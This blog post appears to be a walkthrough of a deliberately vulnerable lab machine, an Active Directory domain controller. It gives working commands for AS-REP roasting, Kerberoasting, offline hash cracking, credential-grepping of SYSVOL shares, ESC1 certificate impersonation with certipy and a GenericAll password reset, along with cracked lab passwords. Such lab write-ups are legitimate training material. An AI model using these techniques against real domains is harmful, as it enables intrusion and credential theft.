---
layout: post
title: "Silly Authority - BlackSite Detailed Walkthrough"
date: 2026-10-01
categories: ["active directory"]
tags: ["AD", "ADCS", "AS-REProasting", "Kerberoasting"]
description: "Today we will pwn SillyAuthority from BlackSite vulnerable machine collection, created by Muhammad Zubair(@bericontraster)"
comments: true
studio_id: "565aa2bb533341bb89019c52e7700ddc"
---
<h2>
Machine Overview
</h2>
<p>
<a href="https://github.com/bericontraster/Blacksite" rel="noreferrer">
 SillyAuthority 
</a>
 is a medium-difficulty Windows machine simulating an enterprise Active Directory service on the NEBULA.local DC that demonstrates the risks of leak sensitive information begins with exposed directory services LDAP, Kerberos, WinRM and SMB and misconfigured ADCS, which allows an attacker to exploit AS-REP roasting attack to obtain hash - then crack to get domain account, Kerberoasting attack to obtain hash of privilege account, Abuse ACl to leveraged GenericAll permissions to reset the administrator local domain account's password.
</p>
<h2>
Reconnaissance
</h2>
<p>
Let’s start a mass scan with autorecon scan toward silly, a host mapping to NEBULA.local 10.10.10.4
</p>
<pre><code>echo '10.10.10.4 silly' &gt;&gt; /etc/hosts</code></pre>
<pre><code>sudo autorecon silly --only-scans-dir --exclude-tags="unsafe,http+long"</code></pre>
<figure><img alt="AutoRecon /open ports" data-studio-image="assets/images/posts/565aa2bb533341bb89019c52e7700ddc/f02c2747-image.png" src="{{ '/assets/images/posts/565aa2bb533341bb89019c52e7700ddc/f02c2747-image.png' | relative_url }}"/><figcaption>
AutoRecon /open ports
</figcaption></figure>
<p>
The scan exposed suspicious services like Kerberos (88), LDAP (389, 636, 3268, 3269), RDP (3389), SMB (445), RPC (135, 593), WinRM (5985) and Directory Partitions table by ldap-search query.
</p>
<figure><img alt="Detailed scan of each service" data-studio-image="assets/images/posts/565aa2bb533341bb89019c52e7700ddc/23df3184-image.png" src="{{ '/assets/images/posts/565aa2bb533341bb89019c52e7700ddc/23df3184-image.png' | relative_url }}"/><figcaption>
Detailed scan of each service
</figcaption></figure>
<p>
Peeping through all them folders, a clue popped up at the /service -tcp-3268-ldap path from AutoRecon using ldapsearch to query the DC over LDAP.
</p>
<figure><img alt="AutoRecon / ldap-search on port 3268" data-studio-image="assets/images/posts/565aa2bb533341bb89019c52e7700ddc/f1ab123c-image.png" src="{{ '/assets/images/posts/565aa2bb533341bb89019c52e7700ddc/f1ab123c-image.png' | relative_url }}"/><figcaption>
AutoRecon / ldap-search on port 3268
</figcaption></figure>
<p>
Anonymous access was enable on Users organizational unit, allowing us to enumerate user accounts without authentication. We can export these usernames to build a user list, which can later be used for AS-REP roasting attacks to identify accounts that do not require pre-authentication.
</p>
<p>
In most organization, usernames commonly follow patterns like first name letter combined with full last name with a dot between (e.g., m.ross), or full first name combined with full last name with a dot between (mike.ross).
</p>
<figure><img alt="username list" data-studio-image="assets/images/posts/565aa2bb533341bb89019c52e7700ddc/9f9858fa-image.png" src="{{ '/assets/images/posts/565aa2bb533341bb89019c52e7700ddc/9f9858fa-image.png' | relative_url }}"/><figcaption>
username list
</figcaption></figure>
<h2>
Initial Access
</h2>
<p>
Trying some common vulnerabilities like RPC anonymous session, SMB guest session, SMB ZeroLogon, SMB Ghost and SMB MS17-010
</p>
<pre><code>rpcclient -U "" -N  silly</code></pre>
<figure><img alt="rpcConnectAnonymous" data-studio-image="assets/images/posts/565aa2bb533341bb89019c52e7700ddc/e13b3818-rpcconnectanonymous.png" src="{{ '/assets/images/posts/565aa2bb533341bb89019c52e7700ddc/e13b3818-rpcconnectanonymous.png' | relative_url }}"/></figure>
<figure><img alt="eumFAILED" data-studio-image="assets/images/posts/565aa2bb533341bb89019c52e7700ddc/d2e9d2cc-eumfailed.png" src="{{ '/assets/images/posts/565aa2bb533341bb89019c52e7700ddc/d2e9d2cc-eumfailed.png' | relative_url }}"/></figure>
<pre><code>netexec smb silly --users</code></pre>
<figure><img alt="SMB null session failed" data-studio-image="assets/images/posts/565aa2bb533341bb89019c52e7700ddc/183d0a5d-image.png" src="{{ '/assets/images/posts/565aa2bb533341bb89019c52e7700ddc/183d0a5d-image.png' | relative_url }}"/><figcaption>
SMB null session failed
</figcaption></figure>
<pre><code>nxc smb silly -u '' -p '' -M zerologon</code></pre>
<figure><img alt="ZeroLogon failed" data-studio-image="assets/images/posts/565aa2bb533341bb89019c52e7700ddc/b937b424-image.png" src="{{ '/assets/images/posts/565aa2bb533341bb89019c52e7700ddc/b937b424-image.png' | relative_url }}"/><figcaption>
ZeroLogon failed
</figcaption></figure>
<pre><code>nxc smb  silly -u '' -p '' -M smbghost</code></pre>
<figure><img alt="SMB Ghost failed" data-studio-image="assets/images/posts/565aa2bb533341bb89019c52e7700ddc/28db9720-image.png" src="{{ '/assets/images/posts/565aa2bb533341bb89019c52e7700ddc/28db9720-image.png' | relative_url }}"/><figcaption>
SMB Ghost failed
</figcaption></figure>
<pre><code>nxc smb silly -u '' -p '' -M ms17-010</code></pre>
<figure><img alt="MS17-010" data-studio-image="assets/images/posts/565aa2bb533341bb89019c52e7700ddc/79c18f4c-image.png" src="{{ '/assets/images/posts/565aa2bb533341bb89019c52e7700ddc/79c18f4c-image.png' | relative_url }}"/><figcaption>
MS17-010
</figcaption></figure>
<p>
Everything hit a dead end, then luck came in clutch for me with the AS-REP attack.
</p>
<h2>
AS-REP Roasting Attack
</h2>
<p>
<strong>
This involves attacking user accounts. An attacker requests the Kerberos Authentication Service (AS) to generate an AS-REP message for a user with the UF_DONT_REQUIRE_PREAUTH flag enabled. Because the AS-REP contains data encrypted with the user's password, the attacker can extract it and run a brute-force or dictionary attack to crack the password.
</strong>
</p>
<pre><code>impacket-GetNPUsers 'NEBULA.local/' -no-pass -dc-ip 10.10.10.4 -usersfile users.txt -format hashcat -outputfile asrep.txt</code></pre>
<figure><img alt="Clutch shot with AS-REP roasting attack" data-studio-image="assets/images/posts/565aa2bb533341bb89019c52e7700ddc/17b4ba0b-findnpuser.png" src="{{ '/assets/images/posts/565aa2bb533341bb89019c52e7700ddc/17b4ba0b-findnpuser.png' | relative_url }}"/><figcaption>
Clutch shot with AS-REP roasting attack
</figcaption></figure>
<p>
Managed to crack user mike.ross's NT hash offline, no cap.
</p>
<pre><code>john asrep.txt -w=/usr/share/wordlists/rockyou.txt</code></pre>
<figure><img alt="plain password of mike ross" data-studio-image="assets/images/posts/565aa2bb533341bb89019c52e7700ddc/b7d9190f-image.png" src="{{ '/assets/images/posts/565aa2bb533341bb89019c52e7700ddc/b7d9190f-image.png' | relative_url }}"/><figcaption>
plain password of mike ross
</figcaption></figure>
<h2>
Discovery
</h2>
<p>
Circling back to where I can put these creds to try: SMB, RPC, and WinRM. Kicking things off with SMB. Check whether i can access any share via mike.ross cred
</p>
<pre><code>smbmap -H 10.10.10.4 -u 'mike.ross' -p 'blink182' -d NEBULA</code></pre>
<figure><img alt="kiemTraQuyenShareMikeRoss" data-studio-image="assets/images/posts/565aa2bb533341bb89019c52e7700ddc/042d3439-kiemtraquyensharemikeross.png" src="{{ '/assets/images/posts/565aa2bb533341bb89019c52e7700ddc/042d3439-kiemtraquyensharemikeross.png' | relative_url }}"/></figure>
<figure><img alt="QuyenShareCuarMikeRoss" data-studio-image="assets/images/posts/565aa2bb533341bb89019c52e7700ddc/816b698c-quyensharecuarmikeross.png" src="{{ '/assets/images/posts/565aa2bb533341bb89019c52e7700ddc/816b698c-quyensharecuarmikeross.png' | relative_url }}"/></figure>
<p>
Finna pull these files down and peep if anything's lookin' sus
</p>
<pre><code>mkdir -p "$HOME/share/smbMikeRoss"/{sysvol,netlogon}; \
smbclient -m SMB3 //10.10.10.4/SYSVOL -U 'NEBULA/mike.ross' \
  -c "lcd $HOME/share/smbMikeRoss/sysvol; recurse ON; prompt OFF; mget *"; \
smbclient -m SMB3 //10.10.10.4/NETLOGON -U 'NEBULA/mike.ross' \
  -c "lcd $HOME/share/smbMikeRoss/netlogon; recurse ON; prompt OFF; mget *"</code></pre>
<pre><code>grep -RInaI -E 'pass(word|wd)?|cpassword|secret|token|cred(ential)?|user(name)?|runas|script|UNC|smb|ldap|admin|flag|proof' \
"$HOME/share/smbMikeRoss/sysvol/NEBULA.local" 2&gt;/dev/null</code></pre>
<pre><code>find "$HOME/share/smbMikeRoss/sysvol/NEBULA.local" -type f \
-regex '.*/\(Groups\|Services\|ScheduledTasks\|Registry\|DataSources\|Printers\)\.xml'</code></pre>
<figure><img alt="Find sensitive information from smb share folder" data-studio-image="assets/images/posts/565aa2bb533341bb89019c52e7700ddc/1c260e6d-image.png" src="{{ '/assets/images/posts/565aa2bb533341bb89019c52e7700ddc/1c260e6d-image.png' | relative_url }}"/><figcaption>
Find sensitive information from smb share folder
</figcaption></figure>
<p>
Ain't found nothing juicy here, so i'm moving on to the next service RPC. If i hit a wall, i'll double back here.
</p>
<pre><code>rpcclient -U 'NEBULA/mike.ross' 10.10.10.4 -c 'srvinfo;querydominfo;enumdomusers;enumdomgroups'</code></pre>
<pre><code>List server, domain, domain users, domain groups</code></pre>
<p>
Oh, these the exact sAMAccountNames right here. Last up, got WinRM, just for Authorization to shut us down
</p>
<pre><code>evil-winRM -i silly -u 'mikeross' -p</code></pre>
<figure><img alt="WinRM Authorization Blocked!" data-studio-image="assets/images/posts/565aa2bb533341bb89019c52e7700ddc/7b962d78-image.png" src="{{ '/assets/images/posts/565aa2bb533341bb89019c52e7700ddc/7b962d78-image.png' | relative_url }}"/><figcaption>
WinRM Authorization Blocked!
</figcaption></figure>
<h2>
Privilege Escalation
</h2>
<h2>
Kerberoasting
</h2>
<p>
<strong>
   Usually gets used after you done popped a domain user. With this attack vector, an attacker got a shot to crack a Service Account's password by capturing TGS-REP packet. This move targets service accounts managed by actual people, not machine accounts ( cuz machine accounts be hella random) 
</strong>
</p>
<pre><code>impacket-GetUserSPNs "NEBULA.local/mike.ross" -dc-ip 10.10.10.4 -request -outputfile tgs.txt</code></pre>
<figure><img alt="Kerberoasting with Mike Ross Cred" data-studio-image="assets/images/posts/565aa2bb533341bb89019c52e7700ddc/0c068592-ker.png" src="{{ '/assets/images/posts/565aa2bb533341bb89019c52e7700ddc/0c068592-ker.png' | relative_url }}"/><figcaption>
Kerberoasting with Mike Ross Cred
</figcaption></figure>
<p>
Successfully bagged that TGS for svc-filesmgr. Time to hit up 'Kỳ Anh Thợ Khóa' to handle this case. If we bust this lock wide open, true to the name, this principle finna hook us up with READ and WRITE privileges on the directory service (e.g., SMB).
</p>
<pre><code>hashcat -D 1 -m 13100 -a 0 ~/share/kerberos/SPN_SilverTicket.out /usr/share/wordlists/rockyou.txt</code></pre>
<figure><img alt="Bagged svc-filesmgr's TGS ticket" data-studio-image="assets/images/posts/565aa2bb533341bb89019c52e7700ddc/22aaa3fe-cracksilverticket.png" src="{{ '/assets/images/posts/565aa2bb533341bb89019c52e7700ddc/22aaa3fe-cracksilverticket.png' | relative_url }}"/><figcaption>
Bagged svc-filesmgr's TGS ticket
</figcaption></figure>
<figure><img alt="Bagged svc-filesmgr's plain password" data-studio-image="assets/images/posts/565aa2bb533341bb89019c52e7700ddc/8f705e8c-cracksilverticket00.png" src="{{ '/assets/images/posts/565aa2bb533341bb89019c52e7700ddc/8f705e8c-cracksilverticket00.png' | relative_url }}"/><figcaption>
Bagged svc-filesmgr's plain password
</figcaption></figure>
<p>
Checking what permissions we got on the SMB share.
</p>
<figure><img alt="SMB share permission of  svc-filesmgr" data-studio-image="assets/images/posts/565aa2bb533341bb89019c52e7700ddc/b54c0f03-kiemtraquyensharesvcfilesmgr.png" src="{{ '/assets/images/posts/565aa2bb533341bb89019c52e7700ddc/b54c0f03-kiemtraquyensharesvcfilesmgr.png' | relative_url }}"/><figcaption>
SMB share permission of  svc-filesmgr
</figcaption></figure>
<figure><img alt="SMB share permission of svc-filesmgr" data-studio-image="assets/images/posts/565aa2bb533341bb89019c52e7700ddc/f7d1bfe1-quyensharecuasvcfile.png" src="{{ '/assets/images/posts/565aa2bb533341bb89019c52e7700ddc/f7d1bfe1-quyensharecuasvcfile.png' | relative_url }}"/><figcaption>
SMB share permission of svc-filesmgr 
</figcaption></figure>
<p>
Soon as i clocked WRITE permissions, my mind went straight to LLMNR poisoning
</p>
<p>
<strong>
LLMNR Poisoning is a move that takes advantage of straight-up flaw in how Windows handles hostname resolution. Basically, when a source endpoint tries to holler at a destination endpoint, the DNS Server catches that packet and checks its DNS Table (DNS Records)  to see if that destination hostname got a matching IP address. If it do, bet, it forwards the packet right to that destination, else DNS Response comes back with field RCODE = NXDOMAIN or NOERROR. At that point, the source endpoint sends out a multicast asking the whole network what IP belongs to that destination hostname. That's when the attacker, who had been posted up listening, raises their hand, fakes being the destination hostname, and runs AS with source endpoint just to snatch NT hash.
</strong>
</p>
<figure><img alt="Discovery on SMB share" data-studio-image="assets/images/posts/565aa2bb533341bb89019c52e7700ddc/f93d6b35-image.png" src="{{ '/assets/images/posts/565aa2bb533341bb89019c52e7700ddc/f93d6b35-image.png' | relative_url }}"/><figcaption>
Discovery on SMB share
</figcaption></figure>
<p>
Since this is an OVA Virtual Machine, it ain't easy to bait a victim into clicking some made-up share for LLMNR Poisoning. After that, i went looking to see if any scheduled tasks were sitting on the SMB share, but came up empty.
</p>
<h3>
Enumerating DC with BloodHound
</h3>
<p>
<strong>
It taps into LDAP query to pick up all Users, Groups, Group Memberships, ACL/ Permissions, Domain Trusts, SPNS,
</strong>
</p>
<p>
<strong>
Logged-on Users, and Local Admins, then lays it all out in a clean map that's easy to read.
</strong>
</p>
<figure><img alt="BloodHound picks up information" data-studio-image="assets/images/posts/565aa2bb533341bb89019c52e7700ddc/3b6be453-image.png" src="{{ '/assets/images/posts/565aa2bb533341bb89019c52e7700ddc/3b6be453-image.png' | relative_url }}"/><figcaption>
BloodHound picks up information
</figcaption></figure>
<figure><img alt="BloodHound picks up information" data-studio-image="assets/images/posts/565aa2bb533341bb89019c52e7700ddc/6cae324a-image.png" src="{{ '/assets/images/posts/565aa2bb533341bb89019c52e7700ddc/6cae324a-image.png' | relative_url }}"/><figcaption>
BloodHound picks up information 
</figcaption></figure>
<p>
The scan generate a zip file with all the deets on DC, which we can toss straight into BloodHound to break it down. After peeping the results, we clocked that H.JOHN user got outbound right GenericAll over N.ADMIN. Literally, it means H.JOHN got full control over N.ADMIN, letting them do stuff like force-change password.
</p>
<h2>
Privilege Escalation with ESC1 (Pass-the-certificate)
</h2>
<p>
<strong>
When the Domain rolls out AD CS (AD Certificate Service), Kerberos gets a whole new lane to prove who you are: instead of just relying on a password, now it'll accept a certificate through PKINIT too.
</strong>
</p>
<p>
<strong>
There's ways to finesse these certs, with 16 known methods right now (the ESC family, ESC1-16). In this case ESC1, the CT (Certificat Template) lets requester fill SAN ( ENROLLEE_SUPPLIES_SUBJECT ) on the certificate, which means allowing requester can fill any privilege account's UPN in SAN
</strong>
</p>
<p>
<strong>
To patch this up and lock down how certs get mapped (Strong Certificate Binding), Microsoft also threw the SID (Security Identifier) attribute straight into the certificate extensions instead of just leaning on the UPN inside the SAN.
</strong>
</p>
<p>
By the way, all principal got caught slipping with that ESC1, i finna attack Harry John to better understand the mechanics of privilege escalation with Active Directory. First off, we gonna request a cert by certipy(https://github.com/ly4k/Certipy)
</p>
<pre><code>certipy-ad req -u 'svc-filesmgr@nebula.local' -p 'monkey1' -dc-ip 10.10.10.4 -dc-host 'Nebula-DC.NEBULA.local' -ca 'NEBULA-NEBULA-DC-CA' -template 'NebulaESC' -upn 'h.john@nebula.local'</code></pre>
<figure><img alt="Harry John has no SID extension (Strong Certificate Binding)" data-studio-image="assets/images/posts/565aa2bb533341bb89019c52e7700ddc/b4554c8a-image.png" src="{{ '/assets/images/posts/565aa2bb533341bb89019c52e7700ddc/b4554c8a-image.png' | relative_url }}"/><figcaption>
Harry John has no SID extension (Strong Certificate Binding)
</figcaption></figure>
<p>
Once .pfx is generated, we can Authenticate Kerberos with it to pull user's NTLM hash
</p>
<figure><img alt="image" data-studio-image="assets/images/posts/565aa2bb533341bb89019c52e7700ddc/1c3f7601-image.png" src="{{ '/assets/images/posts/565aa2bb533341bb89019c52e7700ddc/1c3f7601-image.png' | relative_url }}"/></figure>
<figure><figcaption>
Authenticate Kerberos with certificate
</figcaption></figure>
<figure><img alt="Crack Harry John password" data-studio-image="assets/images/posts/565aa2bb533341bb89019c52e7700ddc/a7be5319-image.png" src="{{ '/assets/images/posts/565aa2bb533341bb89019c52e7700ddc/a7be5319-image.png' | relative_url }}"/><figcaption>
Crack Harry John password
</figcaption></figure>
<p>
Hit up 'Kỳ Anh thợ khóa' and got plain password.
</p>
<p>
Reset the password of n.admin
</p>
<figure><img alt="Reset Nebula Admin's password" data-studio-image="assets/images/posts/565aa2bb533341bb89019c52e7700ddc/f07ea288-image.png" src="{{ '/assets/images/posts/565aa2bb533341bb89019c52e7700ddc/f07ea288-image.png' | relative_url }}"/><figcaption>
Reset Nebula Admin's password
</figcaption></figure>
<p>
Bingo, pwning DC!!!!
</p>
<figure><img alt="Pwnable!" data-studio-image="assets/images/posts/565aa2bb533341bb89019c52e7700ddc/016ce5be-image.png" src="{{ '/assets/images/posts/565aa2bb533341bb89019c52e7700ddc/016ce5be-image.png' | relative_url }}"/><figcaption>
Pwnable!
</figcaption></figure>
